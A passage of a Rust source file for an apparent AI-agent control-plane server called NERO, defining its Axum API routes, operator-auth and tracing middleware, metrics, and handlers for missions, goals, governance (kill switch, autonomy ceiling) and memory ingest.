    "nero-rust-engineer".to_string()
}
fn default_global_scope() -> Vec<String> {
    vec!["global".to_string()]
}
const fn default_l2() -> AutonomyLevel {
    AutonomyLevel::L2
}
const fn default_ttl() -> u64 {
    1800
}

#[derive(Debug, Deserialize)]
struct AutonomyReq {
    ceiling: AutonomyLevel,
}

#[derive(Debug, Deserialize)]
struct KillSwitchReq {
    enabled: bool,
    #[serde(default = "default_op_reason")]
    reason: String,
}

fn default_op_reason() -> String {
    "operator_action".to_string()
}

#[derive(Debug, Deserialize)]
struct EgressReq {
    url: String,
}

#[derive(Debug, Deserialize)]
struct TriggerDreamingReq {
    #[serde(default = "default_manual_trigger")]
    trigger: DreamingTrigger,
    #[serde(default = "default_gains")]
    experiment_gains: Vec<f64>,
}

const fn default_manual_trigger() -> DreamingTrigger {
    DreamingTrigger::Manual
}
fn default_gains() -> Vec<f64> {
    vec![0.02, 0.015]
}

#[derive(Debug, Deserialize)]
struct SqlGuardReq {
    sql: String,
    #[serde(default = "default_sql_mode")]
    mode: SqlGuardMode,
}

const fn default_sql_mode() -> SqlGuardMode {
    SqlGuardMode::StrictReadOnly
}

#[derive(Debug, Deserialize)]
struct FleetQueryParams {
    q: Option<String>,
    letter: Option<String>,
    index_by: Option<FleetIndexBy>,
    gateway: Option<String>,
}

#[derive(Debug, Deserialize)]
struct ChaosPlanReq {
    target: String,
    scenario: ChaosScenario,
    #[serde(default = "default_chaos_secs")]
    duration_secs: u32,
}

const fn default_chaos_secs() -> u32 {
    30
}

#[derive(Debug, Deserialize)]
struct GoalStepReq {
    #[serde(default)]
    satisfied_criterion_ids: Vec<String>,
    #[serde(default)]
    criterion_proofs: Vec<CriterionProof>,
    #[serde(default)]
    operator_signoff: bool,
}

#[derive(Debug, Deserialize)]
struct NeroChatReq {
    message: String,
    /// `"auto"` uses ReflexRouter; or explicit `"general"`, `"coder"`, `"reflex"`.
    #[serde(default = "default_chat_profile")]
    profile: String,
    /// `"standard"` (read+write), `"secret_readonly"` (Ghost: reads memory, zero writes/traces),
    /// or `"detached"` (Blackbox: zero reads, zero writes, zero traces).
    #[serde(default)]
    memory_mode: MemoryMode,
    /// `"all"`, `"work"` or `"personal"`. Left out: the one of the chat, or the one in force.
    #[serde(default)]
    memory_area: Option<MemoryChoice>,
    /// Optional volatile client-side turn history (never persisted server-side in Ghost/Blackbox).
    #[serde(default)]
    history: Vec<EphemeralTurn>,
    /// Enables real ReAct / OpenAI tool calling (`web_search`, `web_fetch`, `mcp_*`, `skills_*`, `sql_inspect`).
    #[serde(default = "default_true_flag")]
    enable_tools: bool,
    /// Optional skill names from `skills/` to inject into the system prompt.
    #[serde(default)]
    active_skills: Vec<String>,
    /// Optional durable append-only session ID (`Standard` mode only; ignored in Ghost & Blackbox).
    #[serde(default)]
    session_id: Option<String>,
    /// DeepSeek / Hermes reasoning effort (`"auto"`, `"none"`, `"low"`, `"medium"`, `"high"`).
    #[serde(default)]
    reasoning_effort: Option<String>,
    #[serde(default)]
    temperature: Option<f64>,
    #[serde(default)]
    max_tokens: Option<u32>,
}

#[derive(Debug, Serialize, Deserialize)]
struct CreateSessionReq {
    title: String,
    #[serde(default = "default_chat_profile")]
    profile: String,
    #[serde(default)]
    memory_area: Option<MemoryChoice>,
}

#[derive(Debug, Serialize, Deserialize)]
struct ForkSessionReq {
    #[serde(default)]
    at_seq: Option<u64>,
    #[serde(default)]
    title: Option<String>,
}

#[derive(Debug, Serialize, Deserialize)]
struct CompactSessionReq {
    #[serde(default = "default_keep_tail")]
    keep_tail: usize,
}

const fn default_keep_tail() -> usize {
    4
}

#[derive(Debug, Deserialize)]
struct ToggleScheduleReq {
    enabled: bool,
}

const fn default_true_flag() -> bool {
    true
}

#[derive(Debug, Deserialize)]
struct ExecuteToolReq {
    tool_name: String,
    #[serde(default)]
    arguments: serde_json::Value,
    #[serde(default)]
    memory_mode: MemoryMode,
    #[serde(default)]
    memory_area: Option<MemoryChoice>,
    #[serde(default = "default_exec_agent")]
    agent_name: String,
    /// Optional session ID for server-side cross-call dataflow (`tainted` / `read_private_data`) tracking.
    #[serde(default)]
    session_id: Option<String>,
}

fn default_exec_agent() -> String {
    "nero-core".to_string()
}

fn default_chat_profile() -> String {
    "auto".to_string()
}

fn parse_postgres_host_port(url: &str) -> Option<String> {
    let rest = url
        .strip_prefix("postgresql://")
        .or_else(|| url.strip_prefix("postgres://"))
        .unwrap_or(url);
    let after_auth = rest.rsplit_once('@').map_or(rest, |(_, h)| h);
    let host_port = after_auth.split('/').next()?.trim();
    if host_port.is_empty() {
        return None;
    }
    if host_port.contains(':') {
        Some(host_port.to_string())
    } else {
        Some(format!("{host_port}:5432"))
    }
}

// =============================================================================
// Axum 0.8 Router & W3C TraceContext Middleware
// =============================================================================

/// Builds the complete pure-Rust NERO AI v4.0 Axum Control Plane router.
pub fn build_router(state: Arc<NeroControlPlane>) -> Router {
    Router::new()
        .route("/", get(ui_handler))
        .route("/site", get(public_site_handler))
        .route("/llms.txt", get(llms_txt_handler))
        .route("/mcp", post(mcp_jsonrpc_handler))
        .route("/metrics", get(metrics_handler))
        .route("/api/v1/health", get(health_handler))
        .route("/api/v1/overview", get(overview_handler))
        .route("/api/v1/persistence/status", get(persistence_status))
        .route("/api/v1/domains", get(local_domains_handler))
        .route("/api/v1/events/stream", get(sse_handler))
        .route("/api/v1/missions", get(list_missions).post(create_mission))
        .route("/api/v1/missions/{id}/{action}", post(control_mission))
        .route(
            "/api/v1/missions/{id}/priority",
            patch(reprioritize_mission),
        )
        .route("/api/v1/goals", get(list_goals).post(create_goal))
        .route("/api/v1/goals/{id}/authorize", post(authorize_goal))
        .route(
            "/api/v1/world/nodes",
            get(list_world_nodes).post(upsert_world_node),
        )
        .route("/api/v1/world/blast-radius/{key}", get(blast_radius))
        .route(
            "/api/v1/memory/items",
            get(memory_choice::list_memory).post(ingest_memory),
        )
        .route(
            "/api/v1/memory/choice",
            get(memory_choice::get_choice).put(memory_choice::put_choice),
        )
        .route("/api/v1/memory/sort", post(memory_choice::sort_memories))
        .route("/api/v1/memory/search", post(search_memory))
        .route("/api/v1/memory/ppr-search", post(ppr_search_memory))
        .route("/api/v1/context/mask-observations", post(mask_observations))
        .route("/api/v1/artifacts/claim-check", post(pack_claim_check))
        .route("/api/v1/agents/reflex", post(classify_reflex))
        .route("/api/v1/agents/spawn", post(spawn_specialist))
        .route("/api/v1/chat", post(autonomous_chat))
        .route("/api/v1/chat/stream", post(autonomous_chat_stream))
        .route("/api/v1/gpu/status", get(gpu_status))
        .route("/api/v1/gpu/hardware", get(gpu_hardware))
        .route("/api/v1/skills", get(list_skills))
        .route("/api/v1/evolution/archive", get(list_archive))
        .route("/api/v1/dreaming/trigger", post(trigger_dreaming))
        .route("/api/v1/arena/leaderboard", get(arena_leaderboard))
        .route(
            "/api/v1/governance/grants",
            get(list_grants).post(upsert_grant),
        )
        .route("/api/v1/governance/grants/{id}", delete(revoke_grant))
        .route(
            "/api/v1/governance/mcp-pins",
            get(list_mcp_pins).post(pin_mcp_tool),
        )
        .route("/api/v1/governance/autonomy", put(set_autonomy))
        .route("/api/v1/governance/kill-switch", post(toggle_kill_switch))
        .route("/api/v1/egress/check", post(egress_check))
        .route("/api/v1/audit/verify", get(verify_audit))
        .route("/api/v1/sentinel/fleet", get(sentinel_fleet))
        .route("/api/v1/sentinel/fleet/audit", post(sentinel_fleet_audit))
        .route(
            "/api/v1/sentinel/targets",
            post(sentinel_inventory::register_target),
        )
        .route(
            "/api/v1/sentinel/targets/{name}",
            delete(sentinel_inventory::remove_target),
        )
        .route(
            "/api/v1/sentinel/targets/{name}/check",
            post(sentinel_inventory::check_target),
        )
        .route(
            "/api/v1/sentinel/targets/{name}/trend",
            get(sentinel_history::target_trend),
        )
        .route(
            "/api/v1/sentinel/targets/{name}/history",
            get(sentinel_inventory::target_history),
        )
        .route(
            "/api/v1/sentinel/discovery",
            get(sentinel_discovery::discovery_status).post(sentinel_discovery::run_discovery),
        )
        .route(
            "/api/v1/sentinel/monitors",
            get(sentinel_monitors::list_monitors).post(sentinel_monitors::register_monitor),
        )
        .route(
            "/api/v1/sentinel/monitors/{name}",
            delete(sentinel_monitors::remove_monitor),
        )
        .route(
            "/api/v1/sentinel/monitors/{name}/check",
            post(sentinel_monitors::check_monitor),
        )
        .route(
            "/api/v1/sentinel/monitors/{name}/metrics",
            get(sentinel_monitors::monitor_metrics),
        )
        .route("/api/v1/sentinel/alerts", get(sentinel_alerts::list_alerts))
        .route(
            "/api/v1/sentinel/alerts/{id}/acknowledge",
            post(sentinel_alerts::acknowledge_alert),
        )
        .route(
            "/api/v1/sentinel/alerts/{id}/resolve",
            post(sentinel_alerts::resolve_alert),
        )
        .route(
            "/api/v1/sentinel/alerts/{id}/diagnose",
            post(sentinel_diagnosis::diagnose_alert),
        )
        .route(
            "/api/v1/sentinel/alerts/{id}/diagnoses",
            get(sentinel_diagnosis::list_diagnoses),
        )
        .route(
            "/api/v1/sentinel/notes",
            get(sentinel_notes::list_notes).put(sentinel_notes::put_note),
        )
        .route(
            "/api/v1/sentinel/notes/{name}",
            delete(sentinel_notes::delete_note),
        )
        .route("/api/v1/knowledge", get(knowledge::overview))
        .route("/api/v1/knowledge/document", get(knowledge::document))
        .route("/api/v1/knowledge/run", post(knowledge::run))
        .route("/api/v1/library", get(library::view_library))
        .route("/api/v1/library/search", get(library::search))
        .route("/api/v1/library/refresh", post(library::refresh))
        .route("/api/v1/approvals", get(approvals::list_approvals))
        .route("/api/v1/approvals/{id}/approve", post(approvals::approve))
        .route("/api/v1/approvals/{id}/reject", post(approvals::reject))
        .route(
            "/api/v1/sentinel/notifications/test",
            post(sentinel_alerts::test_notification),
        )
        .route("/api/v1/sentinel/forecast", post(sentinel_forecast))
        .route(
            "/api/v1/sentinel/watch-log",
            post(sentinel_alerts::watch_log),
        )
        .route("/api/v1/sentinel/sql-guard", post(sentinel_sql_guard))
        .route("/api/v1/sentinel/hypopg-evaluate", post(sentinel_hypopg))
        .route("/api/v1/sentinel/ralph/decide", post(sentinel_ralph))
        .route("/api/v1/sentinel/sql-packs", get(sentinel_sql_packs))
        .route("/api/v1/sentinel/chaos/plan", post(sentinel_chaos_plan))
        .route("/api/v1/sentinel/proxmox/status", get(sentinel_proxmox))
        .route("/api/v1/harness/capabilities", get(harness_capabilities))
        .route("/api/v1/harness/skills", get(harness_list_disk_skills))
        .route(
            "/api/v1/harness/mcp/servers",
            get(harness_list_mcp_servers).post(harness_register_mcp_server),
        )
        .route(
            "/api/v1/harness/hooks",
            get(harness_list_hooks).post(harness_register_hook),
        )
        .route("/api/v1/harness/hooks/fire", post(harness_fire_hook))
        .route(
            "/api/v1/harness/tools/dispatch",
            post(harness_dispatch_tool),
        )
        .route("/api/v1/harness/tools/execute", post(harness_execute_tool))
        .route("/api/v1/harness/wasm/run", post(harness_wasm_run))
        .route(
            "/api/v1/harness/goals",
            get(harness_list_goals).post(harness_start_goal),
        )
        .route("/api/v1/harness/goals/{id}", get(harness_get_goal))
        .route("/api/v1/harness/goals/{id}/step", post(harness_step_goal))
        .route("/api/v1/harness/goals/{id}/stop", post(harness_stop_goal))
        .route(
            "/api/v1/harness/sessions",
            get(harness_list_sessions).post(harness_create_session),
        )
        .route("/api/v1/harness/sessions/{id}", get(harness_get_session))
        .route(
            "/api/v1/harness/sessions/{id}/fork",
            post(harness_fork_session),
        )
        .route(
            "/api/v1/harness/sessions/{id}/compact",
            post(harness_compact_session),
        )
        .route(
            "/api/v1/harness/sessions/{id}/sharegpt",
            get(harness_export_sharegpt),
        )
        .route(
            "/api/v1/harness/schedules",
            get(harness_list_schedules).post(harness_create_schedule),
        )
        .route(
            "/api/v1/harness/schedules/tick",
            post(harness_tick_schedules),
        )
        .route(
            "/api/v1/harness/schedules/{id}",
            patch(harness_toggle_schedule).delete(harness_delete_schedule),
        )
        .route(
            "/api/v1/harness/schedules/{id}/run",
            post(harness_run_schedule),
        )
        .route("/api/v1/observability/portals", get(observability_portals))
        .route(
            "/api/v1/observability/timeseries",
            get(observability_timeseries),
        )
        .route(
            "/api/v1/observability/vector/sync",
            post(observability_vector_sync),
        )
        .route(
            "/api/v1/observability/vector/search",
            post(observability_vector_search),
        )
        .route("/v1/models", get(openai_models))
        .route("/v1/chat/completions", post(openai_chat_completions))
        .route("/v1/embeddings", post(openai_embeddings))
        .layer(middleware::from_fn_with_state(
            Arc::clone(&state),
            trace_and_metrics_mw,
        ))
        .with_state(state)
}

async fn trace_and_metrics_mw(
    State(st): State<Arc<NeroControlPlane>>,
    req: Request,
    next: Next,
) -> Response {
    st.http_requests_total.fetch_add(1, Ordering::Relaxed);
    let trace_hdr = req
        .headers()
        .get("traceparent")
        .and_then(|v| v.to_str().ok())
        .map(ToString::to_string)
        .unwrap_or_else(|| {
            let tid = Uuid::new_v4().simple().to_string();
            let sid = &Uuid::new_v4().simple().to_string()[..16];
            format!("00-{tid}-{sid}-01")
        });

    if st.require_operator_auth {
        let path = req.uri().path();
        let needs_auth = (path.starts_with("/api/v1/") && path != "/api/v1/health")
            || path.starts_with("/v1/")
            || path == "/mcp";
        if needs_auth && !st.gateway.verify_admin_headers(req.headers()) {
            let mut resp = (
                StatusCode::UNAUTHORIZED,
                Json(serde_json::json!({ "error": "operator_token_required" })),
            )
                .into_response();
            if let Ok(val) = HeaderValue::from_str(&trace_hdr) {
                resp.headers_mut().insert("traceparent", val);
            }
            return resp;
        }
    }

    let mut resp = next.run(req).await;
    if let Ok(val) = HeaderValue::from_str(&trace_hdr) {
        resp.headers_mut().insert("traceparent", val);
    }
    resp
}

async fn ui_handler() -> Html<&'static str> {
    Html(MISSION_CONTROL_HTML)
}

async fn public_site_handler() -> Html<&'static str> {
    Html(PUBLIC_SITE_HTML)
}

async fn llms_txt_handler() -> impl IntoResponse {
    (
        [(header::CONTENT_TYPE, "text/plain; charset=utf-8")],
        LLMS_TXT,
    )
}

async fn metrics_handler(State(st): State<Arc<NeroControlPlane>>) -> String {
    let gw_metrics = st.gateway.prometheus_metrics().await;
    let gpu_metrics = st.gpu.prometheus_metrics().await;
    let rtr_metrics = st.router.prometheus_metrics();
    let target_metrics = st.sentinel_target_metrics() + &st.sentinel_alert_metrics();
    let tps_last = st.observability.chat_tps_x100_last.load(Ordering::Relaxed) as f64 / 100.0;
    format!(
        "# HELP nero_api_requests_total Total HTTP requests handled by Rust nero-apid.\n\
         # TYPE nero_api_requests_total counter\n\
         nero_api_requests_total {}\n\
         # HELP nero_api_active_missions Number of tracked missions.\n\
         # TYPE nero_api_active_missions gauge\n\
         nero_api_active_missions {}\n\
         # HELP nero_api_claim_check_blobs Number of offloaded Temporal Claim-Check blobs.\n\
         # TYPE nero_api_claim_check_blobs gauge\n\
         nero_api_claim_check_blobs {}\n\
         # HELP nero_sentinel_forensic_incidents Total forensic incidents detected by The Watcher.\n\
         # TYPE nero_sentinel_forensic_incidents gauge\n\
         nero_sentinel_forensic_incidents {}\n\
         # HELP nero_ai_chat_requests_total Total AI inference turns routed via nero-apid.\n\
         # TYPE nero_ai_chat_requests_total counter\n\
         nero_ai_chat_requests_total {}\n\
         # HELP nero_ai_chat_tokens_total Total AI completion tokens generated.\n\
         # TYPE nero_ai_chat_tokens_total counter\n\
         nero_ai_chat_tokens_total {}\n\
         # HELP nero_ai_chat_latency_ms_last Latest AI chat turn latency in milliseconds.\n\
         # TYPE nero_ai_chat_latency_ms_last gauge\n\
         nero_ai_chat_latency_ms_last {}\n\
         # HELP nero_ai_chat_tps_last Latest AI decode speed in tokens per second.\n\
         # TYPE nero_ai_chat_tps_last gauge\n\
         nero_ai_chat_tps_last {:.2}\n\
         # HELP nero_harness_hooks_fired_total Total lifecycle hook evaluations.\n\
         # TYPE nero_harness_hooks_fired_total counter\n\
         nero_harness_hooks_fired_total {}\n\
         # HELP nero_harness_hooks_blocked_total Total tool/stop events blocked by lifecycle hooks.\n\
         # TYPE nero_harness_hooks_blocked_total counter\n\
         nero_harness_hooks_blocked_total {}\n\
         # HELP nero_vector_points_synced_total Total 1024-dim memory vectors synced into Qdrant.\n\
         # TYPE nero_vector_points_synced_total gauge\n\
         nero_vector_points_synced_total {}\n\
         # HELP nero_otlp_spans_exported_total Total OpenInference OTLP spans exported to Arize Phoenix.\n\
         # TYPE nero_otlp_spans_exported_total counter\n\
         nero_otlp_spans_exported_total {}\n\
         # HELP nero_pg_write_errors_total Total failed PostgreSQL 19.0 write operations.\n\
         # TYPE nero_pg_write_errors_total counter\n\
         nero_pg_write_errors_total {}\n\
         {target_metrics}{gw_metrics}{gpu_metrics}{rtr_metrics}",
        st.http_requests_total.load(Ordering::Relaxed),
        st.list_missions().len(),
        st.artifacts.count(),
        st.sentinel.watcher.incidents_total(),
        st.observability.chat_requests_total.load(Ordering::Relaxed),
        st.observability.chat_tokens_total.load(Ordering::Relaxed),
        st.observability.chat_latency_ms_last.load(Ordering::Relaxed),
        tps_last,
        st.observability.hooks_fired_total.load(Ordering::Relaxed),
        st.observability.hooks_blocked_total.load(Ordering::Relaxed),
        st.observability
            .vector_points_synced_total
            .load(Ordering::Relaxed),
        st.observability
            .otlp_spans_exported_total
            .load(Ordering::Relaxed),
        st.pg.write_errors_total(),
    )
}

async fn health_handler(State(st): State<Arc<NeroControlPlane>>) -> Json<serde_json::Value> {
    let pg_ok = st.check_postgres_reachable().await;
    Json(serde_json::json!({
        "status": "ok",
        "runtime": "rust",
        "version": VERSION,
        "postgres_connected": pg_ok,
        "valkey_connected": st.gateway.has_valkey(),
        "opa_connected": st.gateway.has_opa(),
        "kill_switch": st.gateway.kill_switch_enabled(),
        "autonomy_ceiling": st.gateway.global_autonomy_ceiling(),
        "active_grants": st.gateway.list_grants().len(),
        "pinned_mcp_tools": st.gateway.list_mcp_pins().len(),
    }))
}

async fn overview_handler(State(st): State<Arc<NeroControlPlane>>) -> Json<serde_json::Value> {
    let pg_ok = st.check_postgres_reachable().await;
    let audit = st.gateway.verify_audit().await;
    let gpu = st.gpu.telemetry().await;
    let missions = st.list_missions();
    let goals = st.goals.list_goals();
    let grants = st.gateway.list_grants();
    let mcp_pins = st.gateway.list_mcp_pins();
    let models = st.router.list_models();
    let memories_len = st.memory.list_items().len();

    Json(serde_json::json!({
        "version": VERSION,
        "runtime": "rust",
        "governance": {
            "kill_switch": st.gateway.kill_switch_enabled(),
            "autonomy_ceiling": st.gateway.global_autonomy_ceiling(),
            "active_grants": grants.len(),
            "pinned_mcp_tools": mcp_pins.len(),
            "audit_valid": audit.valid,
            "audit_events": audit.checked_rows,
            "postgres_connected": pg_ok,
            "valkey_connected": st.gateway.has_valkey(),
            "opa_connected": st.gateway.has_opa(),
            "admin_auth_enabled": st.gateway.has_admin_token(),
        },
        "gpu": gpu,
        "counts": {
            "missions": missions.len(),
            "goals": goals.len(),
            "world_nodes": st.world.list_nodes().len(),
            "memories": memories_len,
            "skills": st.skills.list_skills().len() + st.harness.skills.list().len(),
            "evolution_nodes": st.rsi.list_archive().len(),
            "dreaming_sessions": st.dreaming.list_sessions().len(),
            "claim_check_blobs": st.artifacts.count(),
            "ephemeral_agents": st.spawner.list_active().len(),
        },
        "missions": missions,
        "goals": goals,
        "grants": grants,
        "mcp_pins": mcp_pins,
        "models": models,
        "sentinel": st.sentinel.summary_json(),
        "harness": {
            "name": "NERO Native Rust Harness (Hermes x DeepSeek Synthesis)",
            "hooks_registered": st.harness.hooks.list().len(),
            "tools_registered": st.harness.tools.list_tool_descriptors().len(),
            "disk_skills_loaded": st.harness.skills.list().len(),
            "mcp_servers": st.harness.tools.list_mcp_servers().len(),
            "sessions": st.harness.sessions.list().len(),
            "schedules": st.harness.scheduler.list().len(),
            "goal_runs": st.harness.goals.list_runs().len(),
        },
    }))
}

async fn sse_handler(State(st): State<Arc<NeroControlPlane>>) -> impl IntoResponse {
    let Json(snapshot) = overview_handler(State(st)).await;
    let payload = serde_json::to_string(&snapshot).unwrap_or_else(|_| "{}".to_string());
    (
        [(header::CONTENT_TYPE, "text/event-stream")],
        format!("event: snapshot\ndata: {payload}\n\n"),
    )
}

async fn list_missions(State(st): State<Arc<NeroControlPlane>>) -> Json<Vec<Mission>> {
    Json(st.list_missions())
}

async fn create_mission(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(req): Json<CreateMissionReq>,
) -> Result<(StatusCode, Json<Mission>), (StatusCode, Json<serde_json::Value>)> {
    let idem_key = extract_idempotency_key(&headers, &st.gateway, "POST:/api/v1/missions");
    let fp = request_fingerprint(&req);
    let _idem_guard = match idem_key {
        Some(ref k) => Some(st.idempotency.lock_key(k).await),
        None => None,
    };
    if let Some(ref k) = idem_key {
        match st.idempotency.lookup_durable(&st.gateway, k, fp).await {
            IdempotencyLookup::Hit(status, val) => {
                if let Ok(cached) = serde_json::from_value::<Mission>(val) {
                    return Ok((status, Json(cached)));
                }
            }
            IdempotencyLookup::Conflict => {
                return Err((
                    StatusCode::CONFLICT,
                    Json(serde_json::json!({ "error": "idempotency_key_payload_mismatch" })),
                ));
            }
            IdempotencyLookup::Miss => {}
        }
    }
    let memory_area = st
        .memory_choice_for(req.memory_area, None)
        .await
        .map_err(json_error)?;
    let routed = ReflexRouter::classify(&req.objective);
    let now = Timestamp::now();
    let mission = Mission {
        id: Uuid::new_v4().to_string(),
        title: req.title,
        objective: req.objective,
        assigned_agent: req.assigned_agent.unwrap_or(routed.target_agent),
        status: MissionStatus::Queued,
        priority: req.priority.unwrap_or(5).clamp(1, 10),
        reflex_queue: routed.target_queue,
        category: routed.category,
        memory_area,
        created_at: now,
        updated_at: now,
    };
    st.pg
        .record_write("create_mission", st.pg.upsert_mission(&mission).await)
        .map_err(|e| {
            (
                StatusCode::SERVICE_UNAVAILABLE,
                Json(serde_json::json!({ "error": "pg_persistence_failed", "detail": e })),
            )
        })?;
    st.missions
        .write()
        .unwrap_or_else(|e| e.into_inner())
        .insert(mission.id.clone(), mission.clone());
    if let Some(k) = idem_key {
        if let Ok(v) = serde_json::to_value(&mission) {
            st.idempotency
                .put_durable(&st.gateway, k, fp, StatusCode::CREATED, v)
                .await;
        }
    }
    Ok((StatusCode::CREATED, Json(mission)))
}

async fn control_mission(
    State(st): State<Arc<NeroControlPlane>>,
    Path((id, action)): Path<(String, String)>,
) -> Result<Json<Mission>, StatusCode> {
    let next_status = match action.as_str() {
        "pause" => MissionStatus::Paused,
        "resume" | "execute" => MissionStatus::Running,
        "cancel" => MissionStatus::Cancelled,
        _ => return Err(StatusCode::BAD_REQUEST),
    };
    // Per-mission async lock serializes concurrent execute/pause/cancel across PG .await!
    let _mission_lock = st.lock_mission(&id).await;
    let worker_key = format!("mission:{id}");
    if action == "execute" {
        if st.gateway.kill_switch_enabled() {
            return Err(StatusCode::FORBIDDEN);
        }
        let already_running = {
            let g = st.missions.read().unwrap_or_else(|e| e.into_inner());
            let m = g.get(&id).ok_or(StatusCode::NOT_FOUND)?;
            m.status == MissionStatus::Running
        } || st
            .active_workers
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .contains_key(&worker_key);
        if already_running {
            return Err(StatusCode::CONFLICT);
        }
    }
    let mut candidate = {
        let g = st.missions.read().unwrap_or_else(|e| e.into_inner());
        g.get(&id).cloned().ok_or(StatusCode::NOT_FOUND)?
    };
    candidate.status = next_status;
    candidate.updated_at = Timestamp::now();
    st.pg
        .record_write("control_mission", st.pg.upsert_mission(&candidate).await)
        .map_err(|_| StatusCode::SERVICE_UNAVAILABLE)?;
    st.missions
        .write()
        .unwrap_or_else(|e| e.into_inner())
        .insert(candidate.id.clone(), candidate.clone());

    if matches!(action.as_str(), "pause" | "cancel") {
        st.cancel_worker(&worker_key);
    }

    // When explicitly executed, dispatch ONE tracked, cancellable background GoalRun worker.
    if action == "execute" {
        let cp_bg = Arc::clone(&st);
        let m_id = candidate.id.clone();
        let m_title = candidate.title.clone();
        let m_obj = candidate.objective.clone();
        let m_area = candidate.memory_area;
        let m_profile = if candidate.reflex_queue == "rust_coding" {
            "coder".to_string()
        } else {
            "general".to_string()
        };
        let worker_key_bg = worker_key.clone();
        let jh = tokio::spawn(async move {
            let run = cp_bg.harness.goals.prepare_run(&StartGoalRequest {
                objective: format!("[Mission: {m_title}] {m_obj}"),
                profile: m_profile,
                max_iterations: 4,
                memory_mode: MemoryMode::Standard,
                memory_area: Some(m_area),
                enable_tools: true,
                acceptance_criteria: vec!["mission_step_verified".to_string()],
            });
            if cp_bg
                .pg
                .record_write(
                    "mission.upsert_goal_run",
                    cp_bg.pg.upsert_goal_run(&run).await,
                )
                .is_ok()
            {
                cp_bg.harness.goals.commit_run(run.clone());
                if let Ok(Some(stepped)) = tokio::time::timeout(
                    std::time::Duration::from_secs(90),
                    cp_bg.harness.goals.step_once(
                        &run.id,
                        &cp_bg.harness.hooks,
                        &cp_bg.gateway,
                        &cp_bg.harness.tools,
                        &cp_bg.router,
                        &cp_bg.memory,
                        &cp_bg.harness.skills,
                        &[],
                        &[],
                        false,
                    ),
                )
                .await
                {
                    cp_bg.store_unsaved_memories().await;
                    let _ = cp_bg.pg.record_write(
                        "mission.step.upsert_goal_run",
                        cp_bg.pg.upsert_goal_run(&stepped).await,
                    );
                }
            }
            let updated_m = {
                let mut g = cp_bg.missions.write().unwrap_or_else(|e| e.into_inner());
                g.get_mut(&m_id).map(|m| {
                    if m.status == MissionStatus::Running {
                        m.status = MissionStatus::AwaitingApproval;
                        m.updated_at = Timestamp::now();
                    }
                    m.clone()
                })
            };
            if let Some(um) = updated_m {
                let _ = cp_bg.pg.record_write(
                    "mission.step.upsert_mission",
                    cp_bg.pg.upsert_mission(&um).await,
                );
            }
            cp_bg
                .active_workers
                .write()
                .unwrap_or_else(|e| e.into_inner())
                .remove(&worker_key_bg);
        });
        st.active_workers
            .write()
            .unwrap_or_else(|e| e.into_inner())
            .insert(worker_key, jh.abort_handle());
    }
    Ok(Json(candidate))
}

async fn reprioritize_mission(
    State(st): State<Arc<NeroControlPlane>>,
    Path(id): Path<String>,
    Json(req): Json<PriorityReq>,
) -> Result<Json<Mission>, StatusCode> {
    let _mission_lock = st.lock_mission(&id).await;
    let mut candidate = {
        let g = st.missions.read().unwrap_or_else(|e| e.into_inner());
        g.get(&id).cloned().ok_or(StatusCode::NOT_FOUND)?
    };
    candidate.priority = req.priority.clamp(1, 10);
    candidate.updated_at = Timestamp::now();
    st.pg
        .record_write(
            "reprioritize_mission",
            st.pg.upsert_mission(&candidate).await,
        )
        .map_err(|_| StatusCode::SERVICE_UNAVAILABLE)?;
    st.missions
        .write()
        .unwrap_or_else(|e| e.into_inner())
        .insert(candidate.id.clone(), candidate.clone());
    Ok(Json(candidate))
}

async fn list_goals(State(st): State<Arc<NeroControlPlane>>) -> Json<Vec<Goal>> {
    Json(st.goals.list_goals())
}

async fn create_goal(
    State(st): State<Arc<NeroControlPlane>>,
    Json(goal): Json<Goal>,
) -> Result<(StatusCode, Json<Goal>), StatusCode> {
    st.pg
        .record_write("create_goal", st.pg.upsert_goal(&goal).await)
        .map_err(|_| StatusCode::SERVICE_UNAVAILABLE)?;
    let created = st.goals.create_goal(goal);
    Ok((StatusCode::CREATED, Json(created)))
}

async fn authorize_goal(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Path(id): Path<String>,
    Json(req): Json<AuthorizeGoalReq>,
) -> Result<Json<Goal>, StatusCode> {
    if !st.gateway.verify_admin_headers(&headers) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let mut preview = st
        .goals
        .list_goals()
        .into_iter()
        .find(|g| g.id == id)
        .ok_or(StatusCode::NOT_FOUND)?;
    preview.status = GoalStatus::Active;
    preview.initiative_policy = req.initiative_policy;
    preview.authorized_by = Some("admin".to_string());
    st.pg
        .record_write("authorize_goal", st.pg.upsert_goal(&preview).await)
        .map_err(|_| StatusCode::SERVICE_UNAVAILABLE)?;
    let updated = st
        .goals
        .authorize_goal(&id, "admin", req.initiative_policy)
        .map_err(|_| StatusCode::NOT_FOUND)?;
    Ok(Json(updated))
}

async fn list_world_nodes(State(st): State<Arc<NeroControlPlane>>) -> Json<Vec<WorldNode>> {
    Json(st.world.list_nodes())
}

async fn upsert_world_node(
    State(st): State<Arc<NeroControlPlane>>,
    Json(node): Json<WorldNode>,
) -> (StatusCode, Json<WorldNode>) {
    (StatusCode::CREATED, Json(st.world.upsert_node(node)))
}

async fn blast_radius(
    State(st): State<Arc<NeroControlPlane>>,
    Path(key): Path<String>,
) -> Json<serde_json::Value> {
    Json(serde_json::json!({
        "target": key,
        "impacted_nodes": st.world.compute_blast_radius(&key),
    }))
}

async fn persistence_status(State(st): State<Arc<NeroControlPlane>>) -> Json<PgPersistenceStatus> {
    Json(st.pg.status_snapshot().await)
}

async fn ingest_memory(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(mut item): Json<MemoryItem>,
) -> Result<(StatusCode, Json<MemoryItem>), (StatusCode, Json<serde_json::Value>)> {
    let idem_key = extract_idempotency_key(&headers, &st.gateway, "POST:/api/v1/memory/items");
    let fp = request_fingerprint(&item);
    let _idem_guard = match idem_key {
        Some(ref k) => Some(st.idempotency.lock_key(k).await),
        None => None,
    };
    if let Some(ref k) = idem_key {
        match st.idempotency.lookup_durable(&st.gateway, k, fp).await {
            IdempotencyLookup::Hit(status, val) => {
                if let Ok(cached) = serde_json::from_value::<MemoryItem>(val) {
                    return Ok((status, Json(cached)));
                }
            }
            IdempotencyLookup::Conflict => {
                return Err((
                    StatusCode::CONFLICT,
                    Json(serde_json::json!({ "error": "idempotency_key_payload_mismatch" })),
                ));
            }
            IdempotencyLookup::Miss => {}
        }
    }
    // Anti-trust-spoofing without adding friction: non-admin callers can still write freely
